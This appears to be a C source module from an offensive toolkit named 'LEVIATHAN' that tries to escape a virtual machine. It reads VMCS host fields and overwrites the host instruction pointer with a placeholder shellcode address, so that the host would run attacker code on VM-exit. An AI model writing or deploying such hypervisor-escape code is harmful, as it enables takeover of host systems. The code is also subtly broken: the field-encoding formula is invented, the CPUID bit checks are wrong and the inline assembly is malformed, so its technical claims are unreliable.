/*
 * LEVIATHAN — VMCS MANIPULATION
 *
 * Corrupts VMCS (Virtual Machine Control Structure) fields
 * to break out of a nested VM or escalate from guest to host.
 *
 * Math:
 *   VMCS field encoding: field = (access_type << 30) | (index << 1)
 *   READ: access_type = 0; WRITE: access_type = 1
 *   Guest CS: index = 0x0802
 *   Host CR3: index = 0x2401
 *   Host RIP: index = 0x6C02
 */

#include "../include/advanced.h"
#include <intrin.h>

/* VMCS field access */
#define VMCS_READ(field)    ((field) | (0 << 30))
#define VMCS_WRITE(field)   ((field) | (1 << 30))

/* VMCS field indices */
#define VMCS_GUEST_CR3       0x6802
#define VMCS_HOST_CR3        0x2401
#define VMCS_HOST_RIP        0x6C02
#define VMCS_HOST_RSP        0x6C04
#define VMCS_GUEST_RIP       0x6800
#define VMCS_CTRL_PIN        0x4000
#define VMCS_CTRL_CPU        0x4002

static u64 vmread(u64 field) {
    u64 value;
    __asm__ __volatile__(
        "vmread %%rax, %%rax"
        : "=a"(value)
        : "a"(field)
    );
    return value;
}

static void vmwrite(u64 field, u64 value) {
    __asm__ __volatile__(
        "vmwrite %%rax, %0"
        : "=m"(*(u64 *)value)
        : "a"(field)
    );
}

void ad_vmcs_manipulation(void) {
    /* Check if we're in a VM via CPUID */
    int cpuinfo[4];
    __cpuid(cpuinfo, 1);
    if (!(cpuinfo[2] & (1 << 31))) return;  /* no VMX support */

    /* Check if running inside a hypervisor */
    __cpuid(cpuinfo, 1);
    if (!(cpuinfo[2] & (1 << 21))) {
        g_state.is_hypervisor = 0;
        return;
    }
    g_state.is_hypervisor = 1;

    /* Read current VMCS fields (only works if we're in VMX root) */
    /* In a real exploit, this would require VMX root operation mode,
     * achievable via a kernel driver that enables VMX */

    /* Host CR3 — the physical page table of the host */
    u64 host_cr3 = 0;
    __try {
        host_cr3 = vmread(VMCS_READ(VMCS_HOST_CR3));
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        /* Not in VMX root — VMX instruction fault */
        return;
    }

    /* If we can read host CR3, we know the host's page table base.
     * Attack: modify host RIP to redirect host execution after VM-exit */
    if (host_cr3) {
        /* Write a new host RIP that points to our shellcode */
        /* This would cause the host to execute our code on the next VM-exit */
        u64 new_rip = 0xFFFF800000000000ULL;  /* placeholder for shellcode addr */
        vmwrite(VMCS_WRITE(VMCS_HOST_RIP), new_rip);

        g_state.mod_count++;
    }
}
